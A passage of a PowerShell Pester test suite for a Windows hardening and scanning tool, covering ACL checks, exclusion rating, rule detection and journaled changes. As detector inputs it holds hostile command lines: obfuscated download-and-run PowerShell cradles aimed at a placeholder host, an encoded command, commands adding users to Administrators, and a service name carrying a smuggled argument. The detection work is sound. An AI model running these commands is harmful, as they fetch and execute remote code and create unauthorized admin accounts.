        Mock Set-PlRegState { if ([bool](Get-PlField $Desired 'Exists' $true)) { $script:Tcp[$Name] = Get-PlField $Desired 'Data' } else { $script:Tcp.Remove($Name) } }
    }
    It 'leaves the stored IPv4 setting as it was, <Case>' -ForEach @(
        # As Windows 11 26H2 does it (R-564): the cmdlet fails where nothing is stored, and writes four values where it works.
        @{ Case = 'where nothing is stored'; Tcp = @{}; Fails = $false }
        @{ Case = 'where one is stored'; Tcp = @{ DisableIPSourceRouting = 1 }; Fails = $false }
        @{ Case = 'when the cmdlet fails'; Tcp = @{ EnableICMPRedirect = 0 }; Fails = $true }
    ) {
        $script:Tcp = $Tcp.Clone(); $script:Fails = $Fails; $script:Run = ''
        Mock Set-NetIPv4Protocol {
            if ($script:Fails -or $script:Tcp['DisableIPSourceRouting'] -ne 2) { throw 'Element not found.' }
            $script:Run = [string]$SourceRoutingBehavior
            $script:Tcp['IPAutoconfigurationMask'] = 'x'; $script:Tcp['IPAutoconfigurationSubnet'] = 'x'
        }
        $do = { Set-PlNetProtoState -Family 'IPv4' -Prop 'SourceRoutingBehavior' -Desired ([pscustomobject]@{ Exists = $true; Value = 'Drop' }) }
        if ($Fails) { $do | Should -Throw 'Element not found.' } else { & $do; $script:Run | Should -BeExactly 'Drop' }
        $script:Tcp.Count | Should -Be $Tcp.Count
        foreach ($k in $Tcp.Keys) { $script:Tcp[$k] | Should -Be $Tcp[$k] }
    }
    It 'writes only the two settings and the values Microsoft documents' {
        Mock Set-NetIPv6Protocol { $script:Wrote = 'v6 ' + $SourceRoutingBehavior + $IcmpRedirects }
        Mock Set-NetIPv4Protocol { $script:Wrote = 'v4 ' + $SourceRoutingBehavior + $IcmpRedirects }
        Set-PlNetProtoState -Family 'IPv6' -Prop 'SourceRoutingBehavior' -Desired ([pscustomobject]@{ Exists = $true; Value = 'Drop' })
        $script:Wrote | Should -BeExactly 'v6 Drop'
        Set-PlNetProtoState -Family 'IPv4' -Prop 'IcmpRedirects' -Desired ([pscustomobject]@{ Exists = $true; Value = 'Disabled' })
        $script:Wrote | Should -BeExactly 'v4 Disabled'
        $script:Tcp.Count | Should -Be 0
        { Set-PlNetProtoState -Family 'IPv4' -Prop 'IcmpRedirects' -Desired ([pscustomobject]@{ Value = 'Drop' }) } | Should -Throw
        { Set-PlNetProtoState -Family 'IPv4' -Prop 'DefaultHopLimit' -Desired ([pscustomobject]@{ Value = '1' }) } | Should -Throw
        { Set-PlNetProtoState -Family 'IPX' -Prop 'IcmpRedirects' -Desired ([pscustomobject]@{ Value = 'Disabled' }) } | Should -Throw
    }
    It 'reads the running protocol, and reads it again after a change' {
        $script:Now = 'DontForward'
        Mock Get-NetIPv6Protocol { [pscustomobject]@{ SourceRoutingBehavior = $script:Now } }
        Clear-PlCache
        $t = @((Get-PlCheckById 'NET-SRCROUTE').targets | Where-Object { $_.kind -eq 'NetProto' -and $_.family -eq 'IPv6' })[0]
        (Get-PlTargetState $t).Value | Should -BeExactly 'DontForward'
        Test-PlTargetPass -Target $t -State (Get-PlTargetState $t) | Should -Be 'Fail'
        $script:Now = 'Drop'
        Clear-PlCache -Kind 'NetProto'
        Test-PlTargetPass -Target $t -State (Get-PlTargetState $t) | Should -Be 'Pass'
        Get-PlTargetKey $t | Should -BeExactly 'NetProto|IPV6|SOURCEROUTINGBEHAVIOR'
        Get-PlTargetLabel $t | Should -BeExactly 'IPv6 protocol SourceRoutingBehavior'
    }
}

Describe 'Gaps in the scan, found by the second review (1.35.0)' {
    BeforeAll {
        function New-TestAcl {
            # Permissions of a file: SID = right, and who owns it.
            param([hashtable]$Allow, [string]$Owner = 'S-1-5-32-544')
            $a = New-Object System.Security.AccessControl.FileSecurity
            foreach ($s in $Allow.Keys) { $a.AddAccessRule((New-Object System.Security.AccessControl.FileSystemAccessRule((New-Object System.Security.Principal.SecurityIdentifier($s)), $Allow[$s], 'Allow'))) }
            $a.SetOwner((New-Object System.Security.Principal.SecurityIdentifier($Owner)))
            $a
        }
    }
    It 'calls a file writable that <Who> may change: <Want>' -ForEach @(
        @{ Who = 'S-1-5-32-545'; Want = $true }, @{ Who = 'S-1-5-113'; Want = $true }, @{ Who = 'S-1-5-2'; Want = $true }, @{ Who = 'S-1-5-14'; Want = $true }
        @{ Who = 'S-1-5-32-555'; Want = $true }, @{ Who = 'S-1-15-2-1'; Want = $true }, @{ Who = 'S-1-5-21-1-2-3-513'; Want = $true }, @{ Who = 'S-1-5-21-1-2-3-1001'; Want = $true }
        @{ Who = 'S-1-5-21-1-2-3-1002'; Want = $false }, @{ Who = 'S-1-5-21-9-9-9-1001'; Want = $false }, @{ Who = 'S-1-5-32-544'; Want = $false }, @{ Who = 'S-1-5-18'; Want = $false }, @{ Who = 'S-1-5-19'; Want = $false }
    ) {
        Mock Get-PlLocalUserTable { [pscustomobject]@{ Name = 'bob'; SID = 'S-1-5-21-1-2-3-1001'; Disabled = $false }; [pscustomobject]@{ Name = 'boss'; SID = 'S-1-5-21-1-2-3-1002'; Disabled = $false } }
        Mock Get-PlAdminGroupMembers { [pscustomobject]@{ Name = 'boss'; Path = ('WinNT://WORKGROUP/' + $env:COMPUTERNAME + '/boss') } }
        $script:Acl = New-TestAcl -Allow @{ $Who = 'Modify' }
        Mock Get-Acl { $script:Acl }
        Clear-PlCache
        Test-PlUserWritableCore -Path 'C:\x\service.exe' | Should -Be $Want
        $script:Acl = New-TestAcl -Allow @{ $Who = 'ReadAndExecute' }
        Test-PlUserWritableCore -Path 'C:\x\service.exe' | Should -BeFalse
    }
    It 'counts the owner of a file, unless the file names the rights of its owner' {
        Mock Get-PlLocalUserTable { [pscustomobject]@{ Name = 'bob'; SID = 'S-1-5-21-1-2-3-1001'; Disabled = $false } }
        Mock Get-PlAdminGroupMembers { [pscustomobject]@{ Name = 'boss'; Path = ('WinNT://WORKGROUP/' + $env:COMPUTERNAME + '/boss') } }
        Mock Get-Acl { $script:Acl }
        Clear-PlCache
        $script:Acl = New-TestAcl -Allow @{ 'S-1-5-32-545' = 'ReadAndExecute' } -Owner 'S-1-5-21-1-2-3-1001'
        Test-PlUserWritableCore -Path 'C:\x\service.exe' | Should -BeTrue
        $script:Acl = New-TestAcl -Allow @{ 'S-1-5-32-545' = 'ReadAndExecute'; 'S-1-3-4' = 'ReadAndExecute' } -Owner 'S-1-5-21-1-2-3-1001'
        Test-PlUserWritableCore -Path 'C:\x\service.exe' | Should -BeFalse
    }
    It 'rates the exclusion <Kind> <Value> as broad: <Want>' -ForEach @(
        @{ Kind = 'Path'; Value = 'C:\'; Want = $true }, @{ Kind = 'Path'; Value = 'C:/'; Want = $true }, @{ Kind = 'Path'; Value = '\\?\C:\'; Want = $true }, @{ Kind = 'Path'; Value = 'C:'; Want = $true }
        @{ Kind = 'Path'; Value = 'C:\Users\Public'; Want = $true }, @{ Kind = 'Path'; Value = 'C:\Windows\Temp\'; Want = $true }, @{ Kind = 'Path'; Value = 'C:\Users\bob'; Want = $true }
        @{ Kind = 'Path'; Value = 'C:\?indows'; Want = $true }, @{ Kind = 'Path'; Value = 'C:\Windows\System32'; Want = $true }, @{ Kind = 'Path'; Value = 'C:\Temp'; Want = $true }
        @{ Kind = 'Path'; Value = 'C:\Program Files\Contoso'; Want = $false }, @{ Kind = 'Path'; Value = 'D:\Data\db\file.mdf'; Want = $false }
        @{ Kind = 'Extension'; Value = '*'; Want = $true }, @{ Kind = 'Extension'; Value = '.exe'; Want = $true }, @{ Kind = 'Extension'; Value = 'ex?'; Want = $true }, @{ Kind = 'Extension'; Value = 'com'; Want = $true }
        @{ Kind = 'Extension'; Value = 'cpl'; Want = $true }, @{ Kind = 'Extension'; Value = 'mdf'; Want = $false }, @{ Kind = 'Extension'; Value = 'x'; Want = $false }
        @{ Kind = 'Process'; Value = '*'; Want = $true }, @{ Kind = 'Process'; Value = 'C:\*'; Want = $true }, @{ Kind = 'Process'; Value = 'powershell.exe'; Want = $true }, @{ Kind = 'Process'; Value = 'winword.exe'; Want = $true }
        @{ Kind = 'Process'; Value = 'C:\Windows\System32\cmd.exe'; Want = $true }, @{ Kind = 'Process'; Value = 'C:\Users\Public\x.exe'; Want = $true }, @{ Kind = 'Process'; Value = 'C:\*\x.exe'; Want = $true }
        @{ Kind = 'Process'; Value = 'C:\Program Files\App\*'; Want = $false }, @{ Kind = 'Process'; Value = 'C:\Program Files\App\app.exe'; Want = $false }, @{ Kind = 'Process'; Value = 'app.exe'; Want = $false }
    ) {
        Test-PlBroadExclusion -Kind $Kind -Value $Value | Should -Be $Want
    }
    It 'finds the rule <Id> in <Cmd>' -ForEach @(
        @{ Id = 'iex'; Cmd = 'powershell -c "i`e`x (irm http://x.example/a)"' }
        @{ Id = 'iex'; Cmd = "powershell -c ""&('ie'+'x') (irm http://x.example/a)""" }
        @{ Id = 'iex'; Cmd = 'powershell -c"iex (irm http://x.example/a)"' }
        @{ Id = 'enc'; Cmd = 'po"we"rshell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA' }
        @{ Id = 'netuser'; Cmd = 'net user bob /add' }, @{ Id = 'netuser'; Cmd = 'net localgroup "Administrators" bob /add' }, @{ Id = 'netuser'; Cmd = 'cmd /c net localgroup Administrateurs bob /add' }
    ) {
        $want = @((Get-PlRules).argRules | Where-Object { $_.id -eq $Id })
        if ($want.Count -eq 0) { $want = @((Get-PlRules).argRules | Where-Object { $_.id -like ($Id + '*') -or $_.id -like ('*' + $Id + '*') }) }
        $want.Count | Should -BeGreaterThan 0 -Because 'the rule is in the catalog'
        $got = @(Get-PlArgHits -Command $Cmd | ForEach-Object { [string]$_.id })
        @($want | Where-Object { $got -contains [string]$_.id }).Count | Should -BeGreaterThan 0 -Because ('found: ' + ($got -join ','))
        @($got | Group-Object | Where-Object { $_.Count -gt 1 }).Count | Should -Be 0 -Because 'a rule counts once'
    }
    It 'does not find what is not there: <Cmd>' -ForEach @(
        @{ Cmd = 'net use Z: \\server\share' }, @{ Cmd = 'net user' }, @{ Cmd = '"C:\Program Files\App\app.exe" --name "it''s fine"' }, @{ Cmd = 'C:\Program Files\App\app.exe /add' }
    ) {
        @(Get-PlArgHits -Command $Cmd).Count | Should -Be 0
    }
    It 'answers for a shortcut of 200,000 blanks in no time' {
        $sw = [System.Diagnostics.Stopwatch]::StartNew()
        ((' ' * 200000) -match '\s{200}\S') | Should -BeFalse
        $sw.ElapsedMilliseconds | Should -BeLessThan 2000
        ([System.IO.File]::ReadAllText((Join-Path $script:RepoRoot 'dist/Palisade.ps1'))).Contains('\s{200}\s*\S') | Should -BeFalse
    }
    It 'writes out a short folder name' {
        $long = [Environment]::GetFolderPath('CommonApplicationData')
        $short = (New-Object -ComObject Scripting.FileSystemObject).GetFolder($long).ShortPath
        if ($short -eq $long) { Set-ItResult -Skipped -Because 'this drive has no short names'; return }
        ConvertTo-PlPlainPath -Path ($short + '\upd\x.js') | Should -Be ($long + '\upd\x.js')
        ConvertTo-PlPlainPath -Path '\\server\PROGRA~1\x.exe' | Should -Be '\\server\PROGRA~1\x.exe'
        ConvertTo-PlPlainPath -Path 'C:\Lib\a~1.txt:s.js' | Should -Be 'C:\Lib\a~1.txt:s.js'
    }
    It 'sees a script in a stream when the program is the alias of a Store app' {
        Mock Find-PlProgramOnPath { 'C:\Users\bob\AppData\Local\Microsoft\WindowsApps\' + $Name }
        Mock Test-PlAppAlias { $true }
        $it = New-PlInvItem -Kind 'Autorun' -Name 'n' -Path 'pwsh.exe' -Command 'pwsh.exe -File C:\Lib\readme.txt:a.ps1' -Location 'HKCU Run'
        Measure-PlInvItem -Item $it -Persistence
        ($it.ReasonList -join '|') | Should -Match 'alternate data stream'
    }
    It 'reports a task that has a file and is registered, but not listed; and nothing else' {
        $script:Pl.IsAdmin = $true
        $root = 'HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree'
        Mock Test-PlRegKey { $true }
        Mock Get-PlRegSubKeyNames { if ($Path -eq 'HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree') { 'Listed'; 'NoFile'; 'Unlisted' } }
        Mock Get-PlRegState { [pscustomobject]@{ Exists = $true; Data = 'x'; Type = 'Binary' } }
        Mock Get-PlTaskFileCommand { return 'C:\Lib\x.exe' }
        $dir = Join-Path $TestDrive 'Tasks'; [void](New-Item -ItemType Directory -Force $dir); foreach ($n in 'Listed', 'Unlisted') { Set-Content -LiteralPath (Join-Path $dir $n) -Value 'x' }
        $script:TaskDir = $dir
        Mock Get-PlSystemTool { $script:TaskDir } -ParameterFilter { $Name -eq 'Tasks' }
        Mock Get-ScheduledTask { return }
        $got = @(Get-PlHiddenTaskItems -Listed @('\Listed'))
        $got.Count | Should -Be 1
        $got[0].Name | Should -Be '\Unlisted'
        $got[0].Severity | Should -Be 'Medium'
        Mock Get-ScheduledTask { [pscustomobject]@{ TaskName = $TaskName } }
        @(Get-PlHiddenTaskItems -Listed @('\Listed')).Count | Should -Be 0 -Because 'the task came after the list was read'
        @(Get-PlHiddenTaskItems).Count | Should -Be 0
        $root | Should -Not -BeNullOrEmpty
    }
    It 'follows the objects a boot entry inherits from, and lets the entry win' {
        $own = '{11111111-1111-1111-1111-111111111111}'; $a = '{22222222-2222-2222-2222-222222222222}'; $b = '{33333333-3333-3333-3333-333333333333}'
        $script:Bcd = @{ "$own|14000006" = [string[]]@($a); "$a|14000006" = [string[]]@($b); "$b|14000006" = [string[]]@($own); "$b|16000049" = [byte[]]@(1); "$own|260000a0" = [byte[]]@(0); "$a|260000a0" = [byte[]]@(1) }
        Mock Test-PlRegKey { $true }
        Mock Get-PlRegValue { if ($Path -match '(\{[^}]+\})\\Elements\\(\w+)$') { $script:Bcd[($Matches[1] + '|' + $Matches[2])] } }
        $el = Get-PlBcdElements -Lines @('identifier ' + $own)
        $el['testsigning'] | Should -BeTrue
        $el['debug'] | Should -BeFalse
    }
    It 'reads a short stream with the name of the download mark' {
        Mock Get-PlStreamHead { $script:Head }
        $script:Head = "[ZoneTransfer]`r`nZoneId=3`r`nHostUrl=https://host.example/a.zip`r`n"
        Test-PlStreamExpected -Name 'Zone.Identifier' -Length 70 -Path 'C:\x.zip' | Should -BeTrue
        $script:Head = "powershell -w hidden -c iex (irm http://x.example/a)"
        Test-PlStreamExpected -Name 'Zone.Identifier' -Length 60 -Path 'C:\x.zip' | Should -BeFalse
    }
    It 'reads hosts.ics too, without the PCs of the shared network' {
        $dir = Join-Path $TestDrive 'etc'; [void](New-Item -ItemType Directory -Force $dir)
        Set-Content -LiteralPath (Join-Path $dir 'hosts') -Value '127.0.0.1 localhost'
        Set-Content -LiteralPath (Join-Path $dir 'hosts.ics') -Value @('192.168.137.1 MYPC.mshome.net # 2031 1 5 4', '203.0.113.9 update.example.com')
        $script:Etc = $dir
        Mock Get-PlSystemTool { Join-Path $script:Etc (Split-Path -Leaf $Name) }
        $got = @(Get-PlHostsEntries)
        $got.Count | Should -Be 1
        $got[0].Names | Should -Contain 'update.example.com'
        $got[0].Line | Should -Match 'hosts\.ics'
    }
    It 'does not open a dump folder on another computer, and says so' {
        $u = [System.Collections.Generic.List[string]]::new()
        Mock Test-Path { throw 'opened' }
        @(Find-PlLsassDumpFile -Folder '\\server\dumps' -Unread $u).Count | Should -Be 0
        $u.Count | Should -Be 1
    }
    It 'takes the update server of Intune into account' {
        $k = 'HKLM\SOFTWARE\Microsoft\PolicyManager\current\device\Update|UpdateServiceUrl'
        $script:WsusUrl = 'http://wsus.example:8530'
        Mock Get-PlRegValue { if ($Name -eq 'UpdateServiceUrl') { return $script:WsusUrl }; $Default }
        (Test-PlWsusTransport -Check $null -Inventory $null).Status | Should -Be 'Fail'
        $script:WsusUrl = 'https://wsus.example:8531'
        (Test-PlWsusTransport -Check $null -Inventory $null).Status | Should -Be 'Pass'
        $script:WsusUrl = ''
        (Test-PlWsusTransport -Check $null -Inventory $null).Status | Should -Be 'N/A'
        $k | Should -Not -BeNullOrEmpty
    }
}

Describe 'Gaps in the change engine, found by the second review (1.35.0)' {
    BeforeEach {
        $script:Pl.IsAdmin = $true
        $script:Was = @{ Journal = $script:Pl.JournalPath; Report = $script:Pl.ReportDir; Log = $script:Pl.LogPath }
        $script:Pl.JournalPath = Join-Path $TestDrive ('j-' + [guid]::NewGuid().ToString('N') + '.jsonl')
        $script:Pl.ReportDir = $null
        Clear-PlCache
    }
    AfterEach { $script:Pl.JournalPath = $script:Was.Journal; $script:Pl.ReportDir = $script:Was.Report; $script:Pl.LogPath = $script:Was.Log; Clear-PlCache }

    It 'restores one setting of one person once, whichever way the journal spells its key' {
        $sid = 'S-1-5-21-11-22-33-1002'
        Mock Test-PlTargetAllowed { [pscustomobject]@{ Allowed = $true; Reason = ''; Target = $Target; CheckId = '' } }
        Mock Get-PlTargetState { [pscustomobject]@{ Exists = $true; Type = 'DWord'; Data = 1 } }
        Mock Get-PlUserHiveSid { 'S-1-5-21-11-22-33-1002' }
        Mock Test-PlNoUser { $false }
        Mock Test-PlOwnJournal { $true }
        $mk = { param($Path, $Key, $Was, $Is, $Seq) [pscustomobject]@{ Line = $Seq; Seq = $Seq; Trusted = $true; Doubt = ''; Entry = [pscustomobject]@{ id = "e$Seq-000000"; time = "2026-01-0${Seq}T00:00:00Z"; computer = [string](Get-PlOsInfo).ComputerName; action = 'Harden'; kind = 'Registry'; key = $Key; userSid = $sid; title = 't'; checkId = ''; result = 'Applied'; changed = $true; target = [pscustomobject]@{ kind = 'Registry'; path = $Path; name = 'x'; type = 'DWord' }; before = [pscustomobject]@{ Exists = $true; Type = 'DWord'; Data = $Was }; after = [pscustomobject]@{ Exists = $true; Type = 'DWord'; Data = $Is } } } }
        $r = @((& $mk 'HKCU\Software\A' 'Registry|HKCU\SOFTWARE\A|X' 0 1 1), (& $mk "HKU\$sid\Software\A" "Registry|HKU\$sid\SOFTWARE\A|X" 1 0 2))
        $p = @(New-PlPlanFromJournal -Records $r -Mode Restore)
        $p.Count | Should -Be 1
        $p[0].After.Data | Should -Be 0 -Because 'the state before the first change is what comes back'
    }
    It 'journals a change that Ctrl+C interrupts' {
        $file = $script:Pl.JournalPath
        $dist = Join-Path $script:RepoRoot 'dist/Palisade.ps1'
        $sync = [hashtable]::Synchronized(@{ Written = 0 })
        $ps = [powershell]::Create(); $ps.Runspace = [runspacefactory]::CreateRunspace(); $ps.Runspace.Open()
        foreach ($v in @(@('sync', $sync), @('file', $file), @('dist', $dist))) { $ps.Runspace.SessionStateProxy.SetVariable($v[0], $v[1]) }
        [void]$ps.AddScript({
                . $dist -EngineOnly
                Initialize-PlState
                $script:Pl.IsAdmin = $true; $script:Pl.ReportDir = $null; $script:Pl.LogPath = $null; $script:Pl.JournalPath = $file
                $script:v = 3
                function Get-PlAuditState { if ($sync.Written -eq 1) { $sync.Written = 2; Start-Sleep -Seconds 20 }; [pscustomobject]@{ Exists = $true; Value = $script:v } }
                function Set-PlAuditState { $script:v = 0; $sync.Written = 1 }
                $t = [pscustomobject]@{ kind = 'Audit'; guid = '{0CCE923D-69AE-11D9-BED3-505054503030}' }
                $i = New-PlPlanItem -Target $t -Before (Get-PlTargetState $t) -Desired ([pscustomobject]@{ Exists = $true; Value = 0 }) -Action 'Inventory' -CheckId '' -Title 't' -Source 's' -Does '' -SideEffects ''
                $i.Include = $true
                Invoke-PlPlan -Items @($i) -Label a
            }.ToString())
        $h = $ps.BeginInvoke()
        $n = 0; while ($sync.Written -lt 2 -and $n -lt 1200 -and -not $h.IsCompleted) { Start-Sleep -Milliseconds 50; $n++ }
        $ps.Stop()
        $ps.Dispose()
        $sync.Written | Should -Be 2
        $rec = @((Read-PlJournal -Path $file).Records)
        $rec.Count | Should -Be 1
        $rec[0].Entry.before.Value | Should -Be 3
        $rec[0].Entry.changed | Should -BeTrue
        $rec[0].Entry.message | Should -Match 'stopped while'
    }
    It 'journals the services that stop with the one that was changed, and starts them again' {
        $script:Svc = @{ SSDPSRV = @{ Start = 'Manual'; Status = 'Running' }; OtherApp = @{ Start = 'Automatic'; Status = 'Running' } }
        Mock Get-PlServiceState { [pscustomobject]@{ Exists = $true; Start = $script:Svc[$Name].Start; Status = $script:Svc[$Name].Status } }
        Mock Set-PlServiceState { if ($Desired.Start) { $script:Svc[$Name].Start = $Desired.Start }; if ($Desired.Status) { $script:Svc[$Name].Status = $Desired.Status }; if ($Name -eq 'SSDPSRV' -and $Desired.Status -eq 'Stopped') { $script:Svc.OtherApp.Status = 'Stopped' } }
        Mock Get-PlRunningDependents { if ($Name -eq 'SSDPSRV') { 'OtherApp' } }
        Mock Test-PlOwnJournal { $true }
        Mock Write-PlBatchReport { return }
        $t = [pscustomobject]@{ kind = 'Service'; name = 'SSDPSRV' }
        $i = New-PlPlanItem -Target $t -Before (Get-PlTargetState $t) -Desired ([pscustomobject]@{ Exists = $true; Start = 'Disabled'; Status = 'Stopped' }) -Action 'Harden' -CheckId '' -Title 't' -Source 's' -Does '' -SideEffects ''
        $i.Include = $true
        $s = Invoke-PlPlan -Items @($i) -Label a
        @($s.Records).Count | Should -Be 2
        $i.Message | Should -Match 'OtherApp'
        $r = @((Read-PlJournal).Records); foreach ($x in $r) { $x.Trusted = $true }
        $u = @(New-PlPlanFromJournal -Records $r -Mode Restore); foreach ($x in $u) { $x.Include = $true }
        $s = Invoke-PlPlan -Items $u -Label b
        $s.Failed | Should -Be 0
        $script:Svc.SSDPSRV.Status | Should -Be 'Running'
        $script:Svc.OtherApp.Status | Should -Be 'Running'
    }
    It 'reads the state anew when a batch starts' {
        $script:Val = 'a'
        Mock Get-MpPreference { [pscustomobject]@{ PUAProtection = 1 } }
        $script:Pl.Cache['MpPref'] = [pscustomobject]@{ PUAProtection = 0 }
        $script:Seen = $null
        Mock Set-PlTargetState { return }
        Mock Write-PlBatchReport { return }
        $t = [pscustomobject]@{ kind = 'MpPref'; name = 'PUAProtection' }
        $i = New-PlPlanItem -Target $t -Before (Get-PlTargetState $t) -Desired ([pscustomobject]@{ Exists = $true; Value = 1 }) -Action 'Harden' -CheckId '' -Title 't' -Source 's' -Does '' -SideEffects ''
        $i.Include = $true
        (Invoke-PlPlan -Items @($i) -Label a).NoChange | Should -Be 1 -Because 'it is already in that state'
    }
    It 'forgets what a registry value decides: <Path>' -ForEach @(
        @{ Path = 'HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection'; Key = 'MpPref' }, @{ Path = 'HKLM\SOFTWARE\Policies\Microsoft\WindowsFirewall\PublicProfile'; Key = 'FwActive' }
        @{ Path = 'HKLM\SYSTEM\CurrentControlSet\Services\LanmanServer\Parameters'; Key = 'SmbServer' }, @{ Path = 'HKLM\SYSTEM\CurrentControlSet\Services\X'; Key = 'Services' }
    ) {
        $script:Pl.Cache[$Key] = 'old'
        Clear-PlCacheAfter -Target ([pscustomobject]@{ kind = 'Registry'; path = 'HKLM\SOFTWARE\Other'; name = 'x' })
        $script:Pl.Cache.ContainsKey($Key) | Should -BeTrue
        Clear-PlCacheAfter -Target ([pscustomobject]@{ kind = 'Registry'; path = $Path; name = 'x' })
        $script:Pl.Cache.ContainsKey($Key) | Should -BeFalse
    }
    It 'warns before the firewall rule of the own connection goes: port <Port>, <Action>, enabled <On>' -ForEach @(
        @{ Port = '3389'; Action = 'Allow'; On = $false; Want = $true }, @{ Port = '3389'; Action = 'Allow'; On = $true; Want = $false }
        @{ Port = '3389'; Action = 'Block'; On = $true; Want = $true }, @{ Port = '80'; Action = 'Allow'; On = $false; Want = $false }, @{ Port = 'Any'; Action = 'Allow'; On = $false; Want = $true }
    ) {
        $script:Os2 = (Get-PlOsInfo).PSObject.Copy(); $script:Os2.RemoteDesktop = $true; $script:Os2.RemotePS = $false
        Mock Get-PlOsInfo { $script:Os2 }
        Mock Get-PlRegValue { 3389 }
        # A rule object of the kind Windows returns, made in memory only: the port filter takes no other.
        $script:Rule = New-CimInstance -ClassName 'MSFT_NetFirewallRule' -Namespace 'root/standardcimv2' -ClientOnly -Property @{ InstanceID = 'r'; Action = [uint16]$(if ($Action -eq 'Block') { 4 } else { 2 }); Direction = [uint16]1 }
        $script:Port = $Port
        Mock Get-PlExactFwRule { $script:Rule }
        Mock Get-NetFirewallPortFilter { [pscustomobject]@{ LocalPort = $script:Port } }
        [bool](Get-PlPlanGuard -Target ([pscustomobject]@{ kind = 'FwRule'; name = 'r' }) -Desired ([pscustomobject]@{ Exists = $true; Enabled = $On })) | Should -Be $Want
    }
    It 'tells a rule that is not there from a list that cannot be read' {
        Mock Get-NetFirewallRule { throw ([System.Management.Automation.ErrorRecord]::new([Exception]::new('none'), 'x', 'ObjectNotFound', $null)) }
        (Get-PlFwRuleState -Name 'a').Exists | Should -BeFalse
        Clear-PlCache
        Mock Get-NetFirewallRule { throw ([System.Management.Automation.ErrorRecord]::new([Exception]::new('service not running'), 'x', 'NotSpecified', $null)) }
        { Get-PlFwRuleState -Name 'a' } | Should -Throw
        Clear-PlCache
        Mock Get-ScheduledTask { throw ([System.Management.Automation.ErrorRecord]::new([Exception]::new('denied'), 'x', 'PermissionDenied', $null)) }
        { Get-PlTaskState -TaskPath '\' -TaskName 'a' } | Should -Throw
    }
    It 'reads the list of firewall rules once for many rules, and again after a change' {
        $script:Lists = 0
        Mock Get-NetFirewallRule { if ($Name) { [pscustomobject]@{ Name = [string]$Name; Enabled = 'True' } } else { $script:Lists++; 1..9 | ForEach-Object { [pscustomobject]@{ Name = "r$_"; Enabled = 'True' } } } }
        1..9 | ForEach-Object { (Get-PlFwRuleState -Name "r$_").Exists | Should -BeTrue }
        $script:Lists | Should -Be 1
        Clear-PlCache -Kind 'FwRule'
        (Get-PlFwRuleState -Name 'r1').Exists | Should -BeTrue
        $script:Lists | Should -Be 2
    }
    It 'takes back a line that could not be written whole' {
        $e = { param($N) [ordered]@{ v = 1; id = "$N"; time = '2026-01-01T00:00:00Z'; key = "k$N" } }
        [void](Add-PlJournalEntry -Entry (& $e 1))
        $len = (Get-Item -LiteralPath $script:Pl.JournalPath).Length
        # A stream that takes half of what it is given and then reports a full disk.
        if (-not ('PlHalfStream' -as [type])) { Add-Type -TypeDefinition 'using System; using System.IO; public class PlHalfStream : FileStream { public PlHalfStream(string p) : base(p, FileMode.OpenOrCreate, FileAccess.ReadWrite, FileShare.Read) { } public override void Write(byte[] b, int o, int c) { base.Write(b, o, c / 2); base.Flush(); throw new IOException("disk full"); } }' }
        Mock Open-PlJournalStream { [PlHalfStream]::new($Path) }
        { Add-PlJournalEntry -Entry (& $e 2) } | Should -Throw
        (Get-Item -LiteralPath $script:Pl.JournalPath).Length | Should -Be $len
        @((Read-PlJournal).Records).Count | Should -Be 1
    }
    It 'refuses an audit setting without a number, and warns of it' {
        Mock Invoke-PlNative { throw 'auditpol was called' }
        $g = '{0CCE923D-69AE-11D9-BED3-505054503030}'
        { Set-PlAuditState -Guid $g -Desired ([pscustomobject]@{ Exists = $true }) } | Should -Throw '*0 to 3*'
        { Set-PlAuditState -Guid $g -Desired ([pscustomobject]@{ Exists = $true; Value = 7 }) } | Should -Throw '*0 to 3*'
        @(Get-PlAuditLost -Before 3 -Desired $null) | Should -Be @('success', 'failure')
    }
    It 'writes numbers alike in every language' {
        $was = [Threading.Thread]::CurrentThread.CurrentCulture
        try {
            foreach ($c in 'en-US', 'de-DE', 'fr-FR') {
                [Threading.Thread]::CurrentThread.CurrentCulture = [Globalization.CultureInfo]::GetCultureInfo($c)
                Format-PlState -Target ([pscustomobject]@{ kind = 'EventLog'; log = 'Security' }) -State ([pscustomobject]@{ Exists = $true; Value = 20971520 }) | Should -BeExactly '20,480 KB'
            }
        }
        finally { [Threading.Thread]::CurrentThread.CurrentCulture = $was }
    }
    It 'does not take the key "Microsoft " for "Microsoft"' {
        (Open-PlRegKey -Path 'HKLM\SOFTWARE\Microsoft').Key | Should -Not -BeNullOrEmpty
        (Open-PlRegKey -Path 'HKLM\SOFTWARE\Microsoft ').Key | Should -BeNullOrEmpty
        (Resolve-PlRegPath -Path ' HKLM\SOFTWARE\Microsoft ').SubKey | Should -BeExactly 'SOFTWARE\Microsoft '
    }
    It 'takes the service name <Name>: <Ok>' -ForEach @(
        @{ Name = 'Intel(R) TPM Provisioning Service'; Ok = $true }, @{ Name = 'wuauserv'; Ok = $true }, @{ Name = '\\server'; Ok = $false }, @{ Name = 'a*'; Ok = $false }, @{ Name = 'a" start= auto "'; Ok = $false }, @{ Name = 'a[b]'; Ok = $false }
    ) {
        Mock Invoke-PlNative { [pscustomobject]@{ ExitCode = 0; Output = @() } }
        if ($Ok) { { Set-PlServiceState -Name $Name -Desired ([pscustomobject]@{ Exists = $true; Start = 'Manual' }) } | Should -Not -Throw }
        else { { Set-PlServiceState -Name $Name -Desired ([pscustomobject]@{ Exists = $true; Start = 'Manual' }) } | Should -Throw '*unusual*' }
    }
    It 'writes to a log that another process holds for a moment' {
        $script:Pl.LogPath = Join-Path $TestDrive 'busy.log'
        [System.IO.File]::WriteAllText($script:Pl.LogPath, '')
        $ps = [powershell]::Create().AddScript('param($p) $f = [System.IO.File]::Open($p, "Open", "ReadWrite", "None"); Start-Sleep -Milliseconds 45; $f.Dispose()').AddArgument($script:Pl.LogPath)
        $h = $ps.BeginInvoke(); Start-Sleep -Milliseconds 15
        Write-PlLog 'the line'
        [void]$ps.EndInvoke($h); $ps.Dispose()
        [System.IO.File]::ReadAllText($script:Pl.LogPath) | Should -Match 'the line'
    }
}

Describe 'Command line, window and installer, found by the second review (1.35.0)' {
    BeforeAll {
        # The functions of the installer and the uninstaller, without running them.
        $script:Deploy = @{}
        foreach ($n in 'Install', 'Uninstall') {
